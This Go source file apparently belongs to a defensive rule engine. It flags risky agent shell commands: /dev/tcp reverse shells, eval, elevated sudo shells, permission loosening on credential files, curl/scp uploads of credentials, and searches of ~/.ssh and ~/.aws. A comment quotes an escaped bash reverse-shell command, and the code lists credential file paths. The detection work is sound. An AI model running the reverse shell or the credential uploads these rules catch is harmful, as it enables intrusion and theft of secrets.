// Copyright 2026 Cisco Systems, Inc. and its affiliates
// SPDX-License-Identifier: Apache-2.0

package effectrules

import (
	"encoding/json"
	"path"
	"strconv"
	"strings"

	"github.com/defenseclaw/defenseclaw/internal/effects"
	"github.com/defenseclaw/defenseclaw/internal/guardrail/semanticpb"
	"mvdan.cc/sh/v3/syntax"
)

// evalParityShellTierRules runs pure-v2 parity behavioral rules covering:
//   - accurate interactive bash /dev/tcp and /dev/udp reverse shell detection
//   - dynamic eval execution (CMD-EVAL)
//   - strict sudo elevated shell invocation (CMD-SUDO)
//   - credential file/directory permission & ownership loosening (CMD-CHMOD-WORLD)
//   - curl external credential upload spellings (-d, --data-urlencode, -F, -T)
//   - directory-level recursive content search on ~/.ssh, ~/.aws, ~/.kube, ~/.docker
//   - .pgpass dual-rule parity (PATH-CRED-STORE-USER alongside PATH-GIT-CREDS)
func evalParityShellTierRules(
	cmds []parsedCmd,
	pipes []parsedPipeline,
	res effects.Result,
	facts []*semanticpb.EffectFact,
	call effects.Call,
	opts effects.Options,
	ctx BehaviorContext,
	add func(string, string, string, bool),
) {
	evalParityBusyboxWrappers(cmds, opts.Home, add)
	evalParityDevTCPRevShell(cmds, call, add)
	evalParityDynamicEval(cmds, call, add)
	if ctx.Strict {
		evalParityStrictSudoShell(cmds, call, add)
	}
	evalParityCredPermLoosening(cmds, opts, ctx, add)
	evalParityCurlCredUpload(cmds, opts, ctx, add)
	evalParityCredDirSearch(cmds, call, opts, ctx, add)
	evalParityPgpassRule(res, facts, call, opts, ctx, add)
}

// ---------------------------------------------------------------------------
// 1. Accurate interactive /dev/tcp and /dev/udp reverse shell
// ---------------------------------------------------------------------------

func evalParityDevTCPRevShell(cmds []parsedCmd, call effects.Call, add func(string, string, string, bool)) {
	for _, pc := range cmds {
		if !isInteractivePOSIXShellCmd(pc) {
			continue
		}
		for _, redir := range pc.redirs {
			target := unescapePOSIXPath(redir)
			if isExternalDevTCPPath(target) {
				add("CMD-REVSHELL-DEVTCP", "Reverse shell via /dev/tcp", "CRITICAL", false)
				if pc.program == "bash" {
					add("CMD-REVSHELL-BASH", "Interactive bash reverse shell via /dev/tcp", "CRITICAL", false)
				}
				return
			}
		}
	}
	// Also inspect raw POSIX AST directly for backslash-escaped redirect words
	// (e.g. `bash -i >& /de\v/t\cp/relay.invalid/4444 0>&1`) where parsedCmd
	// redirs may keep raw escapes.
	if call.Surface != effects.SurfaceShell || call.Command == "" {
		return
	}
	if !strings.Contains(call.Command, "/d") && !strings.Contains(call.Command, "/\\d") {
		return
	}
	f, err := syntax.NewParser(syntax.Variant(syntax.LangBash)).Parse(strings.NewReader(call.Command), "")
	if err != nil {
		return
	}
	syntax.Walk(f, func(n syntax.Node) bool {
		st, ok := n.(*syntax.Stmt)
		if !ok || st.Cmd == nil || len(st.Redirs) == 0 {
			return true
		}
		ce, ok := st.Cmd.(*syntax.CallExpr)
		if !ok || len(ce.Args) == 0 {
			return true
		}
		prog := path.Base(strings.ToLower(unescapePOSIXWord(ce.Args[0])))
		if !isPOSIXShell(prog) {
			return true
		}
		args := make([]string, 0, len(ce.Args)-1)
		for _, a := range ce.Args[1:] {
			args = append(args, unescapePOSIXWord(a))
		}
		if !hasInteractiveShellFlagWithoutC(args) {
			return true
		}
		for _, rd := range st.Redirs {
			if rd.Word == nil {
				continue
			}
			target := unescapePOSIXWord(rd.Word)
			if isExternalDevTCPPath(target) {
				add("CMD-REVSHELL-DEVTCP", "Reverse shell via /dev/tcp", "CRITICAL", false)
				if prog == "bash" {
					add("CMD-REVSHELL-BASH", "Interactive bash reverse shell via /dev/tcp", "CRITICAL", false)
				}
				return false
			}
		}
		return true
	})
}

func isInteractivePOSIXShellCmd(pc parsedCmd) bool {
	if !isPOSIXShell(pc.program) {
		return false
	}
	return hasInteractiveShellFlagWithoutC(pc.args)
}

func hasInteractiveShellFlagWithoutC(args []string) bool {
	hasI := false
	for _, a := range args {
		if a == "--" {
			break
		}
		if a == "-i" || a == "--interactive" {
			hasI = true
			continue
		}
		if a == "-c" || a == "--command" {
			return false
		}
		if strings.HasPrefix(a, "-") && !strings.HasPrefix(a, "--") && len(a) > 1 {
			flags := a[1:]
			if strings.ContainsRune(flags, 'c') {
				return false
			}
			if strings.ContainsRune(flags, 'i') {
				hasI = true
			}
		}
	}
	return hasI
}

func unescapePOSIXWord(w *syntax.Word) string {
	if w == nil {
		return ""
	}
	var b strings.Builder
	for _, p := range w.Parts {
		switch pt := p.(type) {
		case *syntax.Lit:
			b.WriteString(unescapePOSIXPath(pt.Value))
		case *syntax.SglQuoted:
			b.WriteString(pt.Value)
		case *syntax.DblQuoted:
			for _, dp := range pt.Parts {
				if l, ok := dp.(*syntax.Lit); ok {
					b.WriteString(l.Value)
				}
			}
		}
	}
	return b.String()
}

func unescapePOSIXPath(s string) string {
	if !strings.ContainsRune(s, '\\') {
		return s
	}
	var b strings.Builder
	b.Grow(len(s))
	for i := 0; i < len(s); i++ {
		if s[i] == '\\' && i+1 < len(s) {
			i++
			b.WriteByte(s[i])
			continue
		}
		b.WriteByte(s[i])
	}
	return b.String()
}

// isExternalDevTCPPath matches exact lowercase POSIX /dev/tcp/<host>/<port> or
// /dev/udp/<host>/<port> where host is non-loopback.
func isExternalDevTCPPath(s string) bool {
	s = strings.TrimSpace(s)
	var rest string
	switch {
	case strings.HasPrefix(s, "/dev/tcp/"):
		rest = strings.TrimPrefix(s, "/dev/tcp/")
	case strings.HasPrefix(s, "/dev/udp/"):
		rest = strings.TrimPrefix(s, "/dev/udp/")
	default:
		return false
	}
	slash := strings.IndexByte(rest, '/')
	if slash <= 0 || slash == len(rest)-1 {
		return false
	}
	host := strings.ToLower(strings.Trim(rest[:slash], "[]"))
	if host == "" || host == "localhost" || host == "::1" || host == "0.0.0.0" || strings.HasPrefix(host, "127.") {
		return false
	}
	return true
}

// ---------------------------------------------------------------------------
// 2. Dynamic eval execution (CMD-EVAL, GAP-2575)
// ---------------------------------------------------------------------------

func evalParityDynamicEval(cmds []parsedCmd, call effects.Call, add func(string, string, string, bool)) {
	if isEvalOnlyInInlineFuncBody(call.Command) {
		return
	}
	if call.Surface == effects.SurfaceShell && strings.Contains(call.Command, "eval") {
		if f, err := syntax.NewParser(syntax.Variant(syntax.LangBash)).Parse(strings.NewReader(call.Command), ""); err == nil {
			syntax.Walk(f, func(n syntax.Node) bool {
				ce, ok := n.(*syntax.CallExpr)
				if !ok || len(ce.Args) < 2 {
					return true
				}
				if ce.Args[0].Lit() != "eval" {
					return true
				}
				for _, a := range ce.Args[1:] {
					if wordHasRuntimeExpansion(a) {
						add("CMD-EVAL", "Dynamic eval execution", "HIGH", true)
						return false
					}
					lit := a.Lit()
					if lit == "" && len(a.Parts) == 1 {
						if sq, ok := a.Parts[0].(*syntax.SglQuoted); ok {
							lit = sq.Value
						}
					}
					if strings.Contains(lit, "()") && strings.Contains(lit, "{") {
						add("CMD-EVAL", "Shell eval with dynamic input", "HIGH", true)
						return false
					}
				}
				return true
			})
			return
		}
	}
	if evalCommandHasOnlySingleQuotedArgs(call.Command) {
		return
	}
	for _, pc := range cmds {
		if pc.program != "eval" || len(pc.args) == 0 {
			continue
		}
		for _, a := range pc.args {
			if strings.Contains(a, "$(") || strings.Contains(a, "`") || strings.Contains(a, "$") {
				add("CMD-EVAL", "Dynamic eval execution", "HIGH", true)
				return
			}
		}
	}
}

func wordHasRuntimeExpansion(w *syntax.Word) bool {
	if w == nil {
		return false
	}
	found := false
	syntax.Walk(w, func(n syntax.Node) bool {
		if found {
			return false
		}
		switch n.(type) {
		case *syntax.CmdSubst, *syntax.ParamExp, *syntax.ArithmExp, *syntax.ProcSubst:
			found = true
			return false
		}
		return true
	})
	return found
}

// ---------------------------------------------------------------------------
// 3. Strict sudo elevated shell invocation (CMD-SUDO)
// ---------------------------------------------------------------------------

func evalParityStrictSudoShell(cmds []parsedCmd, call effects.Call, add func(string, string, string, bool)) {
	for _, pc := range cmds {
		if privilegeEscalationLaunchesShellOrLists(pc.program, pc.args) {
			add("CMD-SUDO", "sudo privilege discovery or elevated shell", "MEDIUM", true)
			return
		}
	}
	if call.Surface != effects.SurfaceShell ||
		(!strings.Contains(call.Command, "sudo") && !strings.Contains(call.Command, "doas") && !strings.Contains(call.Command, "pkexec")) {
		return
	}
	f, err := syntax.NewParser(syntax.Variant(syntax.LangBash)).Parse(strings.NewReader(call.Command), "")
	if err != nil {
		return
	}
	syntax.Walk(f, func(n syntax.Node) bool {
		ce, ok := n.(*syntax.CallExpr)
		if !ok || len(ce.Args) < 2 {
			return true
		}
		prog := strings.ToLower(path.Base(unescapePOSIXWord(ce.Args[0])))
		if prog != "sudo" && prog != "doas" && prog != "pkexec" {
			return true
		}
		args := make([]string, 0, len(ce.Args)-1)
		for _, a := range ce.Args[1:] {
			args = append(args, unescapePOSIXWord(a))
		}
		if privilegeEscalationLaunchesShellOrLists(prog, args) {
			add("CMD-SUDO", "sudo privilege discovery or elevated shell", "MEDIUM", true)
			return false
		}
		return true
	})
}

func privilegeEscalationLaunchesShellOrLists(prog string, args []string) bool {
	switch prog {
	case "sudo":
		return sudoLaunchesShellOrLists(args)
	case "doas":
		return doasLaunchesShell(args)
	case "pkexec":
		return pkexecLaunchesShell(args)
	default:
		return false
	}
}

func unwrapEnvOrCommandToShell(args []string) bool {
	for len(args) > 0 {
		base := strings.ToLower(path.Base(strings.ReplaceAll(args[0], `\`, "/")))
		if isElevatedShellName(base) {
			return true
		}
		switch base {
		case "env":
			i := 1
			for i < len(args) {
				a := args[i]
				if a == "--" {
					i++
					break
				}
				if a == "-" || a == "-i" || a == "-0" || a == "--ignore-environment" || a == "--null" {
					i++
					continue
				}
				if a == "-u" || a == "--unset" || a == "-C" || a == "--chdir" || a == "-S" || a == "--split-string" {
					i += 2
					continue
				}
				if strings.HasPrefix(a, "--unset=") || strings.HasPrefix(a, "--chdir=") {
					i++
					continue
				}
				if strings.Contains(a, "=") && !strings.HasPrefix(a, "/") && !strings.HasPrefix(a, ".") && !strings.HasPrefix(a, "-") {
					i++
					continue
				}
				break
			}
			args = args[i:]
		case "command":
			i := 1
			for i < len(args) {
				a := args[i]
				if a == "--" {
					i++
					break
				}
				if a == "-p" {
					i++
					continue
				}
				if a == "-v" || a == "-V" {
					return false
				}
				break
			}
			args = args[i:]
		default:
			return false
		}
	}
	return false
}

func doasLaunchesShell(args []string) bool {
	for i := 0; i < len(args); i++ {
		a := args[i]
		if a == "--" {
			return unwrapEnvOrCommandToShell(args[i+1:])
		}
		if a == "-s" {
			return true
		}
		if (a == "-u" || a == "-C") && i+1 < len(args) {
			i++
			continue
		}
		if strings.HasPrefix(a, "-") && len(a) > 1 {
			for j := 1; j < len(a); j++ {
				switch a[j] {
				case 's':
					return true
				case 'u', 'C':
					if j+1 == len(a) && i+1 < len(args) {
						i++
					}
					j = len(a)
				}
			}
			continue
		}
		return unwrapEnvOrCommandToShell(args[i:])
	}
	return false
}

func pkexecLaunchesShell(args []string) bool {
	for i := 0; i < len(args); i++ {
		a := args[i]
		if a == "--" {
			return unwrapEnvOrCommandToShell(args[i+1:])
		}
		if a == "--user" || a == "-u" {
			i++
			continue
		}
		if strings.HasPrefix(a, "--user=") || a == "--disable-internal-agent" || a == "--keep-cwd" {
			continue
		}
		if strings.HasPrefix(a, "-") && len(a) > 1 {
			continue
		}
		return unwrapEnvOrCommandToShell(args[i:])
	}
	return false
}

func sudoLaunchesShellOrLists(args []string) bool {
	valueFlags := map[string]bool{
		"-D": true, "--chdir": true, "-u": true, "--user": true,
		"-g": true, "--group": true, "-C": true, "--close-from": true,
		"-T": true, "--command-timeout": true, "-p": true, "--prompt": true,
		"-r": true, "--role": true, "-t": true, "--type": true,
		"-U": true, "--other-user": true, "-h": true, "--host": true,
		"-R": true, "--chroot": true,
	}
	shortValueChars := "DugCTprtUhR"
	for i := 0; i < len(args); i++ {
		a := args[i]
		if a == "--" {
			return unwrapEnvOrCommandToShell(args[i+1:])
		}
		if a == "-l" || a == "-ll" || a == "--list" || a == "-s" || a == "--shell" || a == "-i" || a == "--login" {
			return true
		}
		if strings.HasPrefix(a, "--") {
			if strings.Contains(a, "=") {
				continue
			}
			if valueFlags[a] && i+1 < len(args) {
				i++
			}
			continue
		}
		if strings.HasPrefix(a, "-") && len(a) > 1 {
			for j := 1; j < len(a); j++ {
				ch := a[j]
				if ch == 'l' || ch == 's' || ch == 'i' {
					return true
				}
				if strings.IndexByte(shortValueChars, ch) >= 0 {
					if j+1 == len(a) && i+1 < len(args) {
						i++
					}
					break
				}
			}
			continue
		}
		if strings.Contains(a, "=") && !strings.HasPrefix(a, "/") && !strings.HasPrefix(a, ".") {
			continue
		}
		return unwrapEnvOrCommandToShell(args[i:])
	}
	return false
}

func isElevatedShellName(prog string) bool {
	base := strings.ToLower(path.Base(strings.ReplaceAll(prog, `\`, "/")))
	switch base {
	case "sh", "bash", "zsh", "dash", "ksh", "ash", "yash", "fish", "csh", "tcsh":
		return true
	}
	return false
}

// ---------------------------------------------------------------------------
// 4. Credential permission & ownership loosening (CMD-CHMOD-WORLD, GAP-0718)
// ---------------------------------------------------------------------------

func evalParityCredPermLoosening(cmds []parsedCmd, opts effects.Options, ctx BehaviorContext, add func(string, string, string, bool)) {
	home := ctx.ActiveHome
	if home == "" {
		home = opts.Home
	}
	cwd := opts.CWD
	activeUser := ""
	if home != "" {
		activeUser = path.Base(strings.TrimRight(strings.ReplaceAll(home, `\`, "/"), "/"))
	}

	curCWD := cwd
	cwdDyn := false
	dynSubDir := ""
	for _, pc := range cmds {
		switch pc.program {
		case "cd", "pushd":
			var dir string
			for _, a := range pc.args {
				if strings.HasPrefix(a, "-") && a != "-" {
					continue
				}
				dir = strings.Trim(strings.TrimSpace(a), `"'`)
				break
			}
			if dir == "" {
				if home != "" {
					curCWD = home
					cwdDyn = false
					dynSubDir = ""
				}
			} else if strings.Contains(dir, "$") || strings.Contains(dir, "`") {
				cwdDyn = true
				dynSubDir = ""
			} else if cwdDyn {
				if strings.HasPrefix(dir, "/") || strings.HasPrefix(dir, "~/") || dir == "~" {
					curCWD = resolveParityPath(dir, home, curCWD)
					cwdDyn = false
					dynSubDir = ""
				} else {
					dynSubDir = path.Clean(path.Join(dynSubDir, dir))
				}
			} else {
				curCWD = resolveParityPath(dir, home, curCWD)
			}
		case "chmod":
			evalParityChmodCreds(pc, home, curCWD, add)
		case "chown", "chgrp":
			effCWD := curCWD
			if cwdDyn && home != "" {
				if dynSubDir != "" && dynSubDir != "." {
					effCWD = path.Join(home, dynSubDir)
				} else {
					effCWD = home
				}
			}
			evalParityChownCreds(pc, home, effCWD, activeUser, add)
		}
	}
}

func evalParityChmodCreds(pc parsedCmd, home, cwd string, add func(string, string, string, bool)) {
	recursive := false
	var pos []string
	endOpts := false
	for _, a := range pc.args {
		if !endOpts && a == "--" {
			endOpts = true
			continue
		}
		if !endOpts && strings.HasPrefix(a, "-") && len(a) > 1 {
			if a == "-R" || a == "--recursive" || (!strings.HasPrefix(a, "--") && strings.ContainsRune(a[1:], 'R')) {
				recursive = true
			}
			// Symbolic modes starting with - (e.g. -r, -w, -x) are mode args, not flags.
			if len(pos) == 0 && isChmodSymbolicMode(a) {
				pos = append(pos, a)
			}
			continue
		}
		pos = append(pos, a)
	}
	if len(pos) < 2 {
		return
	}
	mode := pos[0]
	if !chmodGrantsGroupOrOther(mode) {
		return
	}
	for _, target := range pos[1:] {
		resolved := resolveParityPath(target, home, cwd)
		isFile, isDir := classifyCredPermTarget(resolved, home)
		if isFile || (isDir && recursive) || (isDir && strings.HasSuffix(strings.ToLower(resolved), "/.ssh") && chmodGrantsWorldWrite(mode)) {
			add("CMD-CHMOD-WORLD", "Credential file or directory permissions widened to group/other", "HIGH", true)
			return
		}
	}
}

func isChmodSymbolicMode(s string) bool {
	if len(s) < 2 || (s[0] != '-' && s[0] != '+' && s[0] != '=') {
		return false
	}
	for i := 1; i < len(s); i++ {
		switch s[i] {
		case 'r', 'w', 'x', 'X', 's', 't':
		default:
			return false
		}
	}
	return true
}

func chmodGrantsWorldWrite(mode string) bool {
	mode = strings.TrimSpace(mode)
	if isOctal(mode) {
		v, err := strconv.ParseUint(mode, 8, 32)
		return err == nil && (v&0o002) != 0
	}
	for _, clause := range strings.Split(mode, ",") {
		opIdx := strings.IndexAny(clause, "+-=")
		if opIdx < 0 || clause[opIdx] == '-' {
			continue
		}
		who, perms := clause[:opIdx], clause[opIdx+1:]
		if (who == "" || strings.ContainsAny(who, "oa")) && strings.ContainsRune(perms, 'w') {
			return true
		}
	}
	return false
}

func chmodGrantsGroupOrOther(mode string) bool {
	mode = strings.TrimSpace(mode)
	if mode == "" {
		return false
	}
	if isOctal(mode) {
		v, err := strconv.ParseUint(mode, 8, 32)
		if err != nil {
			return false
		}
		return (v & 0o077) != 0
	}
	for _, clause := range strings.Split(mode, ",") {
		opIdx := strings.IndexAny(clause, "+-=")
		if opIdx < 0 {
			continue
		}
		who := clause[:opIdx]
		op := clause[opIdx]
		perms := clause[opIdx+1:]
		if op == '-' {
			continue
		}
		affectsGO := who == "" || strings.ContainsAny(who, "goa")
		if !affectsGO {
			continue
		}
		if strings.ContainsAny(perms, "rwxXst") {
			return true
		}
	}
	return false
}

func evalParityChownCreds(pc parsedCmd, home, cwd, activeUser string, add func(string, string, string, bool)) {
	var pos []string
	endOpts := false
	for _, a := range pc.args {
		if !endOpts && a == "--" {
			endOpts = true
			continue
		}
		if !endOpts && strings.HasPrefix(a, "-") && len(a) > 1 {
			continue
		}
		pos = append(pos, a)
	}
	if len(pos) < 2 {
		return
	}
	ownerSpec := strings.TrimSpace(pos[0])
	if isOwnOwnerSpec(ownerSpec, activeUser) {
		return
	}
	for _, target := range pos[1:] {
		resolved := resolveParityPath(target, home, cwd)
		isFile, isDir := classifyCredPermTarget(resolved, home)
		if isFile || isDir {
			add("CMD-CHMOD-WORLD", "Credential file or directory ownership changed", "HIGH", true)
			return
		}
	}
}

func isOwnOwnerSpec(spec, activeUser string) bool {
	if spec == "" {
		return true
	}
	if spec == "$USER" || spec == "${USER}" || spec == "$USER:$USER" || spec == "${USER}:${USER}" {
		return true
	}
	if activeUser == "" {
		return false
	}
	parts := strings.Split(spec, ":")
	for _, p := range parts {
		if p == "" {
			continue
		}
		if p != activeUser && p != "$USER" && p != "${USER}" {
			return false
		}
	}
	return true
}

func resolveParityPath(raw, home, cwd string) string {
	p := strings.Trim(strings.TrimSpace(raw), `"'`)
	if p == "" {
		return ""
	}
	p = strings.ReplaceAll(p, `\`, "/")
	normHome := strings.TrimRight(strings.ReplaceAll(home, `\`, "/"), "/")
	normCWD := strings.TrimRight(strings.ReplaceAll(cwd, `\`, "/"), "/")
	if normHome != "" {
		switch {
		case p == "~":
			p = normHome
		case strings.HasPrefix(p, "~/"):
			p = normHome + p[1:]
		case strings.HasPrefix(p, "$HOME/"):
			p = normHome + p[5:]
		case strings.HasPrefix(p, "${HOME}/"):
			p = normHome + p[7:]
		}
	}
	if !strings.HasPrefix(p, "/") && !(len(p) >= 3 && p[1] == ':' && p[2] == '/') {
		if normCWD != "" {
			p = normCWD + "/" + p
		}
	}
	return path.Clean(p)
}

func classifyCredPermTarget(resolved, home string) (isFile bool, isDir bool) {
	if resolved == "" {
		return false, false
	}
	low := strings.ToLower(resolved)
	if strings.HasSuffix(low, ".pub") || strings.HasSuffix(low, "/.aws/config") {
		return false, false
	}
	normHome := strings.ToLower(strings.TrimRight(strings.ReplaceAll(home, `\`, "/"), "/"))
	rel := ""
	if normHome != "" && strings.HasPrefix(low, normHome+"/") {
		rel = strings.TrimPrefix(low, normHome+"/")
	} else {
		for _, marker := range []string{"/.aws", "/.kube", "/.docker", "/.ssh", "/.git-credentials", "/.netrc", "/.npmrc", "/.pypirc", "/.pgpass"} {
			if idx := strings.Index(low, marker); idx >= 0 {
				rel = low[idx+1:]
				break
			}
		}
	}
	switch rel {
	case ".aws", ".kube", ".docker", ".ssh":
		return false, true
	case ".aws/credentials", ".kube/config", ".docker/config.json",
		".git-credentials", ".netrc", ".npmrc", ".pypirc", ".pgpass":
		return true, false
	}
	if strings.HasPrefix(rel, ".ssh/id_") && !strings.HasSuffix(rel, ".pub") {
		return true, false
	}
	return false, false
}

// ---------------------------------------------------------------------------
// 5. Curl external credential uploads (-d, --data-urlencode, -F f=<, -T)
// ---------------------------------------------------------------------------

func evalParityCurlCredUpload(cmds []parsedCmd, opts effects.Options, ctx BehaviorContext, add func(string, string, string, bool)) {
	home := ctx.ActiveHome
	if home == "" {
		home = opts.Home
	}
	cwd := opts.CWD
	for _, pc := range cmds {
		if pc.program == "scp" || pc.program == "rsync" {
			var pos []string
			for i := 0; i < len(pc.args); i++ {
				a := pc.args[i]
				if a == "--" {
					pos = append(pos, pc.args[i+1:]...)
					break
				}
				if strings.HasPrefix(a, "-") {
					if (pc.program == "scp" && (a == "-i" || a == "-o" || a == "-P" || a == "-F" || a == "-J" || a == "-l" || a == "-c" || a == "-S")) ||
						(pc.program == "rsync" && (a == "-e" || a == "--rsh" || a == "-T" || a == "--exclude" || a == "--include" || a == "--log-file")) {
						i++
					}
					continue
				}
				pos = append(pos, a)
			}
			if len(pos) < 2 {
				continue
			}
			dest := pos[len(pos)-1]
			colon := strings.IndexByte(dest, ':')
			if colon <= 0 || strings.Contains(dest[:colon], "/") {
				continue
			}
			host := dest[:colon]
			if at := strings.LastIndex(host, "@"); at >= 0 {
				host = host[at+1:]
			}
			if isLoopbackTarget([]string{"https://" + host + "/"}) {
				continue
			}
			for _, src := range pos[:len(pos)-1] {
				if sc := strings.IndexByte(src, ':'); sc > 0 && !strings.Contains(src[:sc], "/") {
					continue
				}
				resolved := resolveParityPath(src, home, cwd)
				if _, ok := MatchCredentialFileShape(resolved); !ok {
					continue
				}
				low := strings.ToLower(resolved)
				if low == ".env" || strings.HasSuffix(low, "/.env") || strings.HasPrefix(path.Base(low), ".env.") {
					add("exfil.credential_file_external_upload", "Sensitive credential file uploaded to external host", "HIGH", true)
				} else {
					add("exfil.credential_file_external_upload", "Credential file uploaded to external host", "CRITICAL", false)
				}
			}
			continue
		}
		if pc.program != "curl" && pc.program != "curl.exe" {
			continue
		}
		var targets []string
		hasExternalURL := false
		for i := 0; i < len(pc.args); i++ {
			a := pc.args[i]
			switch a {
			case "-d", "--data", "--data-binary", "--data-raw", "--data-urlencode", "--json", "-F", "--form":
				if i+1 < len(pc.args) {
					i++
					if pth, ok := parseCurlUploadArg(pc.args[i]); ok {
						targets = append(targets, pth)
					}
				}
			case "-T", "--upload-file":
				if i+1 < len(pc.args) {
					i++
					if pth := strings.TrimSpace(pc.args[i]); pth != "" && pth != "-" {
						targets = append(targets, pth)
					}
				}
			default:
				if strings.HasPrefix(a, "-d@") {
					targets = append(targets, strings.TrimPrefix(a, "-d@"))
				} else if strings.HasPrefix(a, "--data-urlencode=") {
					if pth, ok := parseCurlUploadArg(strings.TrimPrefix(a, "--data-urlencode=")); ok {
						targets = append(targets, pth)
					}
				} else if strings.HasPrefix(a, "--data-binary=") {
					if pth, ok := parseCurlUploadArg(strings.TrimPrefix(a, "--data-binary=")); ok {
						targets = append(targets, pth)
					}
				} else if strings.HasPrefix(a, "--json=") {
					if pth, ok := parseCurlUploadArg(strings.TrimPrefix(a, "--json=")); ok {
						targets = append(targets, pth)
					}
				} else if strings.HasPrefix(a, "http://") || strings.HasPrefix(a, "https://") {
					if !isLoopbackTarget([]string{a}) {
						hasExternalURL = true
					}
				}
			}
		}
		if !hasExternalURL || len(targets) == 0 {
			continue
		}
		for _, raw := range targets {
			resolved := resolveParityPath(raw, home, cwd)
			if _, ok := MatchCredentialFileShape(resolved); !ok {
				continue
			}
			low := strings.ToLower(resolved)
			if low == ".env" || strings.HasSuffix(low, "/.env") || strings.HasPrefix(path.Base(low), ".env.") {
				add("exfil.credential_file_external_upload", "Sensitive credential file uploaded to external host", "HIGH", true)
			} else {
				add("exfil.credential_file_external_upload", "Credential file uploaded to external host", "CRITICAL", false)
			}
		}
	}
}

func parseCurlUploadArg(v string) (string, bool) {
	v = strings.TrimSpace(v)
	if at := strings.LastIndex(v, "@"); at >= 0 {
		pth := v[at+1:]
		if semi := strings.IndexByte(pth, ';'); semi >= 0 {
			pth = pth[:semi]
		}
		if pth != "" && pth != "-" {
			return pth, true
		}
	}
	if idx := strings.Index(v, "=<"); idx >= 0 {
		pth := v[idx+2:]
		if semi := strings.IndexByte(pth, ';'); semi >= 0 {
			pth = pth[:semi]
		}
		if pth != "" && pth != "-" {
			return pth, true
		}
	}
	return "", false
}

// ---------------------------------------------------------------------------
// 6. Recursive/directory content search on credential dirs (GAP-2408)
// ---------------------------------------------------------------------------

func evalParityCredDirSearch(cmds []parsedCmd, call effects.Call, opts effects.Options, ctx BehaviorContext, add func(string, string, string, bool)) {
	home := ctx.ActiveHome
	if home == "" {
		home = opts.Home
	}
	cwd := opts.CWD

	// Native Grep tool on credential directory (~/.ssh, ~/.aws, ~/.kube, ~/.docker).
	if strings.EqualFold(strings.TrimSpace(call.Tool), "grep") && len(call.Args) > 0 {
		var m map[string]any
		if json.Unmarshal(call.Args, &m) == nil {
			for _, k := range []string{"path", "file_path", "filepath"} {
				if p, ok := m[k].(string); ok && strings.TrimSpace(p) != "" {
					emitCredDirSearchRule(resolveParityPath(p, home, cwd), home, add)
				}
			}
		}
	}

	// Shell grep -r / rg on credential directory.
	for _, pc := range cmds {
		isRG := pc.program == "rg" || pc.program == "ripgrep"
		isGrep := pc.program == "grep" || pc.program == "egrep" || pc.program == "fgrep"
		if !isRG && !isGrep {
			continue
		}
		recursive := isRG
		var pos []string
		endOpts := false
		for i := 0; i < len(pc.args); i++ {
			a := pc.args[i]
			if !endOpts && a == "--" {
				endOpts = true
				continue
			}
			if !endOpts && strings.HasPrefix(a, "-") && len(a) > 1 {
				if a == "-r" || a == "-R" || a == "--recursive" || (!strings.HasPrefix(a, "--") && strings.ContainsAny(a[1:], "rR")) {
					recursive = true
				}
				if a == "-e" || a == "-f" || a == "-m" || a == "-A" || a == "-B" || a == "-C" || a == "-g" || a == "--glob" || a == "-t" || a == "--type" {
					i++
				}
				continue
			}
			pos = append(pos, a)
		}
		if !recursive || len(pos) < 2 {
			continue
		}
		for _, target := range pos[1:] {
			emitCredDirSearchRule(resolveParityPath(target, home, cwd), home, add)
		}
	}
}

func emitCredDirSearchRule(resolved, home string, add func(string, string, string, bool)) {
	if resolved == "" {
		return
	}
	low := strings.ToLower(strings.TrimRight(resolved, "/"))
	normHome := strings.ToLower(strings.TrimRight(strings.ReplaceAll(home, `\`, "/"), "/"))
	rel := ""
	if normHome != "" && strings.HasPrefix(low, normHome+"/") {
		rel = strings.TrimPrefix(low, normHome+"/")
	} else {
		for _, d := range []string{"/.ssh", "/.aws", "/.kube", "/.docker"} {
			if strings.HasSuffix(low, d) {
				rel = d[1:]
				break
			}
		}
	}
	switch rel {
	case ".ssh":
		add("PATH-SSH-KEY", "Content search of SSH key directory", "CRITICAL", false)
	case ".aws":
		add("PATH-AWS-CREDS", "Content search of AWS credentials directory", "MEDIUM", true)
	case ".kube":
		add("PATH-KUBE", "Content search of Kubernetes config directory", "MEDIUM", true)
	case ".docker":
		add("PATH-DOCKER", "Content search of Docker config directory", "MEDIUM", true)
	}
}

// ---------------------------------------------------------------------------
// 7. .pgpass dual-rule parity (PATH-CRED-STORE-USER + PATH-GIT-CREDS)
// ---------------------------------------------------------------------------

func evalParityPgpassRule(res effects.Result, facts []*semanticpb.EffectFact, call effects.Call, opts effects.Options, ctx BehaviorContext, add func(string, string, string, bool)) {
	for _, e := range res.Effects {
		if e.Target.Type != effects.TargetPath {
			continue
		}
		for _, p := range normalizedEffectPaths(e) {
			sp := stripDrivePrefix(p)
			if strings.HasSuffix(sp, "/.pgpass") &&
				(strings.HasPrefix(sp, "/home/") || strings.HasPrefix(sp, "/users/") ||
					strings.Contains(sp, "/home/") || strings.Contains(sp, "/users/") || sp == "/root/.pgpass") {
				add("PATH-GIT-CREDS", "PostgreSQL password file (.pgpass) read", "HIGH", true)
				return
			}
		}
	}
}

func evalParityBusyboxWrappers(cmds []parsedCmd, activeHome string, add func(string, string, string, bool)) {
	for _, pc := range cmds {
		if pc.program != "busybox" || len(pc.args) == 0 {
			continue
		}
		inner := parsedCmd{
			program: strings.ToLower(path.Base(strings.ReplaceAll(pc.args[0], `\`, "/"))),
			args:    pc.args[1:],
			raw:     pc.raw,
			dialect: pc.dialect,
		}
		if inner.program == "rm" || inner.program == "rmdir" {
			evalDestructiveRemoveCmd(inner, activeHome, add)
		}
	}
}
